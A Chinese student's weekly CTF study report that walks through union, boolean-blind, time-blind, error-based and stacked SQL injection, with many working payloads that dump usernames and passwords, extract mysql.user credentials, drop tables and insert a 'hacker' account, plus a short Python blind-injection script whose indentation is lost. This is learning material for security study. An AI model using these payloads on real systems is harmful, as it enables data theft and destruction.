---
title: "第三周周报"
published: 2026-11-29
description: "SQL 注入的五种类型逐条拆解：联合查询、布尔盲注、时间盲注、报错注入、堆叠注入。"
image: 'cover.jpg'
tags: [CTF, SQL注入, Web, 周报]
direction: ["Web"]
category: 周报
draft: false
lang: ''
---


根据上周周报预测，这周我会学SQL注入漏洞和RCE漏洞，那么他来了

## SQL注入漏洞

### 原理

SQL注入是一种常见的网络攻击技术，攻击者通过在应用程序的输入字段中插入恶意SQL代码，操控数据库执行非预期的操作。这种攻击的核心在于混淆代码与数据的边界，使得用户输入被当作SQL代码执行，而不是纯粹的数据处理。

基本流程如下：

1. 攻击者在输入字段中插入恶意SQL代码。
2. 应用程序将用户输入直接拼接到SQL查询中。
3. 数据库执行包含恶意代码的SQL语句。
4. 攻击者通过修改查询逻辑，获取敏感数据或执行破坏性操作。

### 常见类型

1. **联合查询注入**：利用*UNION*操作符合并查询结果，获取额外数据。
2. **布尔盲注**：通过观察页面返回的布尔状态（如成功或失败）逐步推断数据。
3. **时间盲注**：利用数据库的延时函数（如*SLEEP()*），通过响应时间判断条件真假。
4. **报错注入**：故意触发数据库错误，从错误信息中提取敏感数据。
5. **堆叠注入**：通过分号执行多条SQL语句，实现复杂操作。

### 联合查询注入

 联合查询注入的主要作用是获取数据库中的敏感信息，如用户账号、密码、信用卡信息等。 攻击者可以通过注入恶意的 SQL 语句，绕过应用程序的权限验证机制，获取对数据库的非法访问权限。

#### 步骤

- **确定注入点**：首先需要找到可以进行SQL注入的输入点。通过在URL参数中输入特殊字符（如*'*），观察返回的错误信息，判断是否存在SQL注入漏洞。例如：

```
http://example.com?id=1'
```

如果存在 SQL 注入漏洞，返回可能是数据库错误、500、统一错误页、内容差异、时间差异，也可能什么都不明显返回。如果系统安全，输入特殊字符后通常应返回正常结果或通用错误页，不应泄露数据库细节。

- **判断列数**：使用*ORDER BY*语句判断查询结果的列数。逐步增加列数，直到出现错误。例如：

  ```
  - http://example.com?id=1' ORDER BY 3 --+
    http://example.com?id=1' ORDER BY 4 --+
  ```

  像这样在第四列错误，说明原 SQL 查询结果集的列数只有三列

- **确定显示位**：使用*UNION SELECT*语句，构造与原始查询列数相同的查询，判断哪些列可以显示数据。例如：

  ```
  http://example.com?id=0' UNION SELECT 1,2,3 --+
  ```

  怎样确定看的是1，2，3哪个会被渲染出来

- **查询数据库信息**：利用显示位，查询数据库的相关信息。例如查询数据库名、表名、列名等：

-- 查询数据库名

```
http://example.com?id=0' UNION SELECT 1,2,DATABASE() --+
```

-- 查询表名

```
http://example.com?id=0' UNION SELECT 1,2,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() --+
```

-- 查询列名

```
http://example.com?id=0' UNION SELECT 1,2,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users' --+
```

- **获取敏感数据**：通过查询具体表中的数据，获取敏感信息。例如：

  ```
  http://example.com?id=0' UNION SELECT 1,username,password FROM users --+
  ```

  

那么其中有哪些知识点呢

#### 知识点

1. ORDER BY是SQL语句中的关键字，ORDER BY 关键字用于对结果集按照一个列或者多个列进行排序。ORDER BY 关键字默认按照升序对记录进行排序。如果需要按照降序对记录进行排序，您可以使用 DESC 关键字。

2. UNION是SQL语句中的一种操作符，UNION 操作符用于合并两个或多个 SELECT 语句的结果集。它可以从多个表中选择数据，并将结果集组合成一个结果集。使用 UNION 时，每个 SELECT 语句必须具有相同数量的列，且对应列的数据类型必须相似。

3. DATABASE()返回数据库名

4. GROUP_CONCAT 是 MySQL 中用于将分组内的多行数据合并为单行字符串的聚合函数。GROUP_CONCAT 函数用于将属于同一分组的多个值连接成一个字符串，通常与 `GROUP BY` 一起使用，可以有效地将多行信息压缩到单行显示，便于数据汇总和报表生成。

5. 在数据库中，table_name指的是数据表的名称，用于唯一标识和访问数据库中的表。

6. `information_schema.tables` 是 MySQL 中的一个只读系统视图，用于提供数据库中所有表（包括基表和视图）的元数据，例如表名、表类型、存储引擎、行数、创建时间等。

7. 元数据包括：

   **TABLE_SCHEMA**：表所属数据库名称

   **TABLE_NAME**：表名

   **TABLE_TYPE**：表类型（BASE TABLE、VIEW 等）

   **ENGINE**：存储引擎（如 InnoDB、MyISAM）

   **TABLE_ROWS**：行数（部分引擎为估算值）

   **CREATE_TIME**：表创建时间

   **AUTO_INCREMENT**：下一个自增值

   **TABLE_COLLATION**：默认排序规则

8. “column_name” 的意思是数据库或数据表中的“列名/字段名”，即某一列的名称。 它通常用于表示表中某一列的真实字段名，而不是查询时的别名。

9. information_schema.columns是 MySQL 提供的系统元数据表，用于查询数据库中所有表的列信息，包括列名、数据类型、默认值、是否可为空、索引类型等结构定义。

10. `--` 是 SQL 行注释符,在很多数据库里，`--` 表示从它开始到行尾的内容是注释。`+` 在 URL 查询字符串中通常代表空格,在 `application/x-www-form-urlencoded` 里，`+` 会被解码成空格。所以--+经过 URL 解码后通常等价于-- 

### 布尔盲注

#### 原理

核心原理是通过构造特定的SQL查询语句，利用应用程序对查询结果的不同响应（通常是真或假）来逐步推断数据库中的信息。 由于这种攻击方式不会直接返回数据库的具体内容，而是通过观察应用程序的响应行为（如页面内容的变化、HTTP状态码、响应时间等）来间接获取数据，因此被称为“ 盲注 ”。

#### 步骤

1. **确定注入点**：首先要确定应用程序的哪个部分存在SQL注入漏洞。

   找到一个可以注入 SQL 语句的参数（例如 URL 参数、表单输入等）。

   测试注入点是否支持布尔逻辑，例如：

   ```
   id=1 AND 1=1  -- 返回正常页面 
   id=1 AND 1=2  -- 返回异常页面（如错误或空白）
   ```

   如果响应不同，说明存在布尔盲注的可能性。

2. **确定查询逻辑：**

   通过注入布尔条件，观察页面响应是否变化。例如：

   ```
   id=1 AND (SELECT 1)=1  -- 页面正常 
   id=1 AND (SELECT 1)=2  -- 页面异常
   ```

   确认可以通过布尔条件控制页面行为。

3. **推断数据：**

   使用条件语句逐一猜测数据库中的数据，通常结合以下函数：

   ```
   SUBSTR 或 SUBSTRING：提取字符串的子串。
   ASCII 或 CHAR：将字符转换为 ASCII 值或反之。
   LENGTH：获取字符串长度。
   , <, =：比较值。
   ```

   示例：推断数据库版本的第一个字符：

   ```
   id=1 AND ASCII(SUBSTR((SELECT @@version), 1, 1)) > 65
   ```

   如果页面正常，说明第一个字符的 ASCII 值大于 65（即大于 'A'）。

   继续调整比较值（如 > 66, = 66），缩小范围，直到确定具体字符。

4. **自动化或手动枚举：**

   手动测试效率低，通常使用二分法或自动化工具（如 Burp Suite、SQLMap）来加速猜测。

   例如，通过二分法确定 ASCII 值：

   ```
   id=1 AND ASCII(SUBSTR((SELECT @@version), 1, 1)) > 100  -- 正常 
   id=1 AND ASCII(SUBSTR((SELECT @@version), 1, 1)) > 110  -- 异常
   ```

   说明 ASCII 值在 100 到 110 之间，继续细分。

   提取完整数据：

   重复上述步骤，逐位提取字符串（如表名、列名、数据内容）。

   例如，提取整个数据库版本字符串需要循环测试每个位置的字符。

#### **基本过程**

1. **注入点检测**

   找到一个可以进行注入的参数位置，通常通过简单的测试 `1=1`（始终为真）和 `1=2`（始终为假）的情况观察响应的变化。例如：

   ```
   http://example.com/item?id=1 AND 1=1   --> 页面正常显示
   http://example.com/item?id=1 AND 1=2   --> 页面异常或不同
   ```

   如果响应页面存在显著差异，说明该参数存在布尔盲注的可能性。

2. **推测数据结构**

   使用逐步的逻辑表达式查询数据库元信息：

   ```
   #推测当前使用的数据库：
   id=1 AND DATABASE() LIKE 'test%'
   ```

   判断当前数据库名是否以 `test` 开头。

   ```
   #获取数据库长度：
   id=1 AND LENGTH(DATABASE())=4
   ```

   判断当前数据库名是否为 4 个字符 ，可以写成循环来判断。

   ```
   #字符逐个推测： 假设数据库名长度为 4，逐字符尝试：
   id=1 AND SUBSTRING(DATABASE(), 1, 1)='t'  --> 第一个字符是否是 't'
   id=1 AND SUBSTRING(DATABASE(), 2, 1)='e'  --> 第二个字符是否是 'e'
   id=1 AND SUBSTRING(DATABASE(), 3, 1)='s'  --> 第三个字符是否是 's'
   id=1 AND SUBSTRING(DATABASE(), 4, 1)='t'  --> 第四个字符是否是 't'
   ```

3. **获取表名** 使用 `information_schema.tables` 推测表名：

   ```
   #获取表的数量：
   id=1 AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE())=5
   ```

   判断当前数据库中是否有 5 个表，可以写成循环来判断。

   ```
   #获取表名长度：
   id=1 AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1))=6
   ```

   判断第一个表的名称长度为 6，可以写成循环来判断。

   ```
   #推测表名字符：
   id=1 AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1),1,1)='u'
   ```

4. **获取字段名**

   使用 `information_schema.columns` 获取字段名：

   ```
   #获取字段数量：
   id=1 AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users')=3
   ```

   判断表 `users` 中是否有 3 个字段，可以写成循环来判断。

   ```
   #获取字段名长度，可以写成循环来判断：
   id=1 AND LENGTH((SELECT column_name FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' LIMIT 0,1))=5
   #推测字段名字符，可以写成循环来判断：
   id=1 AND SUBSTRING((SELECT column_name FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' LIMIT 0,1),1,1)='i'
   ```

5. **获取字段值**

   使用逐字符猜测字段值：

   假设字段 `password`在表`users`中：

```
#  获取字段值长度：
id=1 AND LENGTH((SELECT password FROM users LIMIT 0,1))=8
#  获取字段值字符：
id=1 AND SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1)='p'
```

#### 布尔盲注语句参考

```
#获取database的name的长度
select * from aj_report.lesson_user where id = 1 and length(database()) = 9;

#获取database的name的第1个字符
select * from aj_report.lesson_user where id = 1 and substring(database(),1,1) = 'a';

#获取database的name的第2个字符
select * from aj_report.lesson_user where id = 1 and substring(database(),1,2) = 'aj';
select * from aj_report.lesson_user where id = 1 and substring(database(),2,1) = 'j';
......
#获取database的name的第1个字符
select * from aj_report.lesson_user where id = 1 and left(database(),1) = 'a';

#获取database中的表的名字
select * from lesson_user where id=1 AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE())=19;
#获取database中的表的名字的长度(先获取第一个表的名字)
select * from lesson_user where id=1 AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1))=16;
select * from lesson_user where id=1 AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1,1))=2;
......
#获取database中的表的名字的第1个字符
select * from lesson_user where id=1 AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1),1,1)='a';
select * from lesson_user where id=1 AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1),2,1)='u';

#获取lesson_user中字段的个数
select * from aj_report.lesson_user where id=1 AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='lesson_user')=5;

#获取lesson_user中第1个字段的名字的长度
select * from aj_report.lesson_user where id=1 AND LENGTH((SELECT column_name FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='lesson_user' LIMIT 0,1))=3;

#获取lesson_user中第1个字段的名字的第1个字符
select * from aj_report.lesson_user where id=1 AND SUBSTRING((SELECT column_name FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='lesson_user' LIMIT 0,1),1,1)='i';

#获取lesson_user中表的login_name字段中第一个记录的长度
select * from aj_report.lesson_user where id=1 AND LENGTH((SELECT login_name FROM lesson_user LIMIT 0,1))=2;

#获取lesson_user中表的login_name字段中第一个记录的第1个字符
select * from lesson_user where id=1 AND SUBSTRING((SELECT login_name FROM lesson_user LIMIT 0,1),1,1)='1';
```

#### 自动化

由于布尔盲注涉及大量重复的试错过程，通常会使用自动化脚本来执行。这些脚本会自动发送请求，并根据响应来判断每一步的条件是否成立，从而逐步获取数据。

例如，以下是一个使用Python编写的布尔盲注脚本的简化版本：

```
import requests
def boolean_blind_injection(url, true_condition):
for i in range(1, 128): # ASCII码值范围
injection = "' OR ASCII(SUBSTR((SELECT column FROM table), 1, 1)) = {} -- ".format(i)
response = requests.get(url + injection)
if true_condition in response.text:
return chr(i)
return None
\# 使用示例
url = 'http://example.com/vulnerable.php?id=1'
true_condition = 'Welcome back, admin'
result = boolean_blind_injection(url, true_condition)
print('The first character of the data is:', result)
```

在这个脚本中，*boolean_blind_injection*函数会尝试每一个可能的ASCII码值，并检查响应中是否包含*true_condition*字符串。如果包含，说明注入的条件成立，函数返回对应的字符。

#### 知识点

1. *LENGTH(str)*: 返回字符串*str*的长度。
2. *SUBSTR(str, pos, len)*: 从字符串*str*的*pos*位置开始截取长度为*len*的子字符串。
3. *ASCII(str)*: 返回字符串*str*最左侧字符的ASCII码值。
4. *IF(condition, true_value, false_value)*: 如果*condition*为真，则返回*true_value*，否则返回*false_value*。
5. substring 函数用于从字符串中按指定起始位置和长度提取子字符串，例如 SQL 中 `SUBSTRING(string, position, length)` 或 Java 中 `substring(beginIndex, endIndex)`。 substring ()函数的第一个参数是要提取的字符串，第二个参数是起始位置，第三个参数是提取的长度。
6. `COUNT(*)` 统计结果集中所有行的数量，不关心列值是否为 NULL。
7. `LIMIT 0,1`表示从结果集中取第 1 行，即按数据库返回顺序的第一个表名。
8. aj_report.lesson_user是数据库名.表名
9. left函数用于从文本字符串的左侧提取指定数量的字符。它非常适合处理需要截取部分文本的场景。

其实布尔盲注知识点挺多的但是有一部分在UNION联合查询注入里也有就不重复写了

### 时间盲注

时间盲注是一种利用数据库延时函数（如 MySQL 的 `SLEEP()`）通过页面响应时间来判断 SQL 条件是否为真的盲注方式，常用于无回显、无报错的场景。 它通过构造 `IF(条件, SLEEP(n), 0)` 等语句，根据是否出现延时来逐步推断数据库结构和数据内容。

**定义**：基于时间的盲注，通过让数据库执行延时函数来判断条件是否成立。若页面响应延迟与设定时间一致，则条件为真；否则为假。

**适用场景**：

- 页面无回显（无法使用联合注入）
- 页面无报错信息（无法使用报错注入）
- 页面无论 True/False 都返回同一内容（布尔盲注无法使用）

#### 时间盲注的核心原理

时间盲注依赖数据库延时函数，例如：

- **MySQL**：`SLEEP(n)`、`BENCHMARK(count, expr)`
- **PostgreSQL**：`PG_SLEEP(n)`
- **MSSQL**：`WAITFOR DELAY`

```
' AND IF(ASCII(SUBSTRING(database(),1,1))=97, SLEEP(5), 0) --
```

若响应延迟 5 秒，则说明首字符 ASCII 为 97（即 'a'）。

#### 基本步骤

**判断是否存在注入**

```
?id=1' AND IF(1, SLEEP(5), 3) --
```

若响应延迟 5 秒，则说明注入点成立。

**判断数据长度**

```
?id=1' AND IF(LENGTH(database()) = 8, SLEEP(5), 0) --
```

逐步递增长度值，出现延时即为正确长度。

**枚举字符内容**

```
?id=1' AND IF(ASCII(SUBSTR(database(),1,1)) = 115, SLEEP(2), 0) --
```

从 ASCII 32–126 逐个测试，延时即为正确字符。

#### 知识点

1. sleep()函数是计算机程序中用于暂停执行流程的系统函数，可以使进程、任务或线程进入休眠状态，直到计时器到期或收到中断信号后恢复运行。它常用于控制程序执行速度、模拟实时系统、实现动画效果或多线程协调 。
2. sleep()函数在Windows和Linux系统中实现方式和参数单位有所不同。

- **Windows系统**：使用 `Sleep()`，参数单位为**毫秒**，需包含头文件 `#include <windows.h>`。例如，`Sleep(1000);` 表示暂停1秒。
- **Linux/Unix系统**：使用 `sleep()`，参数单位为**秒**，需包含头文件 `#include <unistd.h>`。例如，`sleep(1);` 表示暂停1秒。若需要更精确的微秒级延时，可使用 `usleep(unsigned long usec)`。

### 时间盲注和布尔盲注的区别

| 类型     | 判断方式     | 是否依赖延时 | 效率 | 适用场景                   |
| -------- | ------------ | ------------ | ---- | -------------------------- |
| 布尔盲注 | 页面内容差异 | 否           | 高   | 页面有 True/False 差异     |
| 时间盲注 | 页面响应时间 | 是           | 低   | 页面无差异、无回显、无报错 |

### 报错注入

报错注入是一种利用数据库的某些机制，人为地制造错误条件，使得查询结果能够出现在错误信息中的技术。这种手段在联合查询受限且能返回错误信息的情况下比较好用。

#### 代码逻辑分析

报错注入的核心在于利用数据库的报错函数，例如 MySQL 提供的 *updatexml()* 函数。当第二个参数包含特殊符号时会报错，并将第二个参数的内容显示在报错信息中。例如：

```
?id=1' and updatexml(1, concat(0x7e, version()), 3) -- a
```

在这个例子中，*concat(0x7e, version())* 将特殊符号 *~* 和数据库版本拼接在一起，触发报错并将数据库版本显示在报错信息中。

#### 报错函数

常见的报错函数包括 *updatexml()* 和 *extractvalue()*。这两个函数的第二个参数都要求是符合 XPath 语法的字符串，如果不满足要求就会报错，并且会把查询结果放在报错信息里。

#### 拼接查询结果

通过在参数中拼接查询语句和特殊符号，可以将查询结果显示在报错信息中。例如：

```
?id=1' and updatexml(1, concat(0x7e, (select user from mysql.user limit 1,1)), 3) -- a
```

这个例子中，查询结果 *user* 被拼接到报错信息中并显示出来。

#### 长度限制

*updatexml()* 函数的报错内容长度不能超过32个字符，常用的解决方式有两种：*limit* 分页和 *substr()* 截取字符。例如：

```
?id=-1' and updatexml(1, concat(0x7e, substr((select group_concat(user) from mysql.user), 1, 31)), 3) -- a
```

这个例子中，*substr()* 函数截取了查询结果的前31个字符。

#### 步骤

1. **判断是否报错**：在参数中添加单/双引号，页面报错才可进行下一步。
2. **判断报错条件**：在参数中添加报错函数，检查报错信息是否正常回显。
3. **脱库**：获取所有数据库、表和字段的信息。

例：

以一个测试网站为例，首先在地址栏输入 *?id=1'*，页面出现数据库的报错信息，适合使用报错注入。接下来，获取数据库用户的密码：

```
?id=-1' and updatexml(1, concat('~', substr((select password from mysql.user where user='mituan'), 1, 31)), 3) -- a
```

报错信息中返回了用户密码。

#### 知识点

1. updatexml() 是 MySQL 中用于修改 XML 文档节点内容的函数，语法为 `updatexml(XML_document, XPath_string, new_value)`，但由于其对 XPath 参数的严格校验，会在 XPath 不合法时抛出错误，因此常被用于 SQL 报错注入。

   **XML_document**：字符串格式的 XML 文档。

   **XPath_string**：XPath 路径，用于定位要替换的节点。

   **new_value**：替换后的内容。

2. XML 文档是一种用于结构化、存储和传输数据的文本文件格式，通常以 `<?xml version="1.0" encoding="UTF-8"?>` 开头，并由成对嵌套的自定义标签组成。 XML 强调数据内容而非展示，广泛用于系统配置、跨平台数据交换和网络通信。

3. CONCAT函数用于将多个文本项拼接成一个字符串，在Excel、MySQL等环境中均可使用，Excel中最多可拼接253个参数，而MySQL中若任一参数为NULL则返回NULL。

4. **0x7e** 是一个十六进制数，表示的是 ASCII 字符集中的波浪号（~）。**0x7e** 常用于报错注入技术。以下是一个常见的例子：

   ```
   and Updatexml(1, concat(0x7e, (select group_concat(version())), 0x7e), 1)--+
   
   ```

   在这个例子中，**0x7e** 被用来将查询结果用波浪号（~）包裹起来。这样做的目的是为了在报错信息中更容易识别和提取出所需的信息。

   5.VERSION ()函数可直接查询MySQL服务端版本字符串（如8.0.33），但返回值为字符串而非数字，不可直接用于数值比较；需用SUBSTRING_INDEX和CAST提取并转换主版本号进行判断。 MySQL 的 VERSION () 是一个内置标量函数，调用它不需要任何参数，执行后返回当前服务端的完整版本标识，比如 "8.0.33" 或 "5.7.42-log"。

   6.extractvalue() 是 MySQL/MariaDB 中用于从 XML 文档中根据 XPath 表达式提取节点文本内容的函数，语法为 `EXTRACTVALUE(xml_document, xpath_expression)`，但在 MySQL 8.0+ 已被官方标记为弃用。**xpath_expression**：通常是一个变量名、参数名或配置项名，用来存放一段用于查询 XML 文档的 XPath 语句。

### 堆叠注入

#### 原理

**堆叠注入（Stacked Injection）** 是一种利用 SQL 语句结束符 `;` 在一次请求中执行多条 SQL 语句的攻击方式。与 **联合注入（UNION Injection）** 只能执行查询语句不同，堆叠注入可以执行任意类型的 SQL 语句，包括 增删改查、DDL 操作 等。

#### 核心机制

核心机制 在 MySQL、SQL Server、PostgreSQL 等数据库中，分号表示一条 SQL 语句的结束。当后端数据库访问接口（如 PHP 的 *mysqli_multi_query()*）支持一次执行多条语句时，攻击者可在原有语句后添加分号并拼接新的 SQL，从而突破原语句的限制。

#### 触发条件

1. 存在可控的 SQL 注入点。
2. 后端未过滤 *;* 结束符。
3. 数据库访问接口支持多语句执行（如 *mysqli_multi_query()*）。

#### 示例

```
SELECT * FROM users WHERE id='1';
```

攻击者输入：

```
1'; DROP TABLE users;#
```

最终执行：

```
SELECT * FROM users WHERE id='1'; DROP TABLE users;#
```

第一条语句正常查询，第二条直接删除了 *users* 表。

#### 常见利用方式

**信息获取**：

```
1'; SHOW DATABASES;#
1'; SHOW TABLES;#
1'; SHOW COLUMNS FROM `target_table`;#
```

**数据修改**：

```
1'; INSERT INTO users(id,username,password) VALUES('99','hacker','pass');#
```

**结构更改**：

```
1'; RENAME TABLE `old` TO `new`;#
```

#### 知识点

1. mysqli_multi_query () 函数接受表示查询的字符串值作为参数之一，并在数据库上执行/执行给定的查询。
2. 在MySQL中，删除表是一个常见的操作，但需要谨慎处理，因为一旦执行删除操作，表中的所有数据都将丢失。有三种主要的方法来删除表：*DROP TABLE*、*TRUNCATE TABLE*和*DELETE FROM*。
3. target_table（目标表）是指**在数据迁移、同步或转换过程中，数据最终要被写入或更新的表**。
4. INSERT INTO语句可以用于向表中插入数据

## 疑问

Xpath所有相关知识点还没看

information_schema.tables，GROUP_CONCAT，column_name，information_schema.columns，table_name分不太清，有没有好记一点的方法，看到这里有办法的可以在群里回我。(·ω<)蟹蟹

## RCE漏洞

没学呢。。先欠着(≧ڡ≦\*)

## 复现

spark CTF week2  FLAG 怪盗团·二

说实话这周有点忙，也没复现别的，RCE下周会补上，然后会做很多的sql注入的题（真的很多吗？）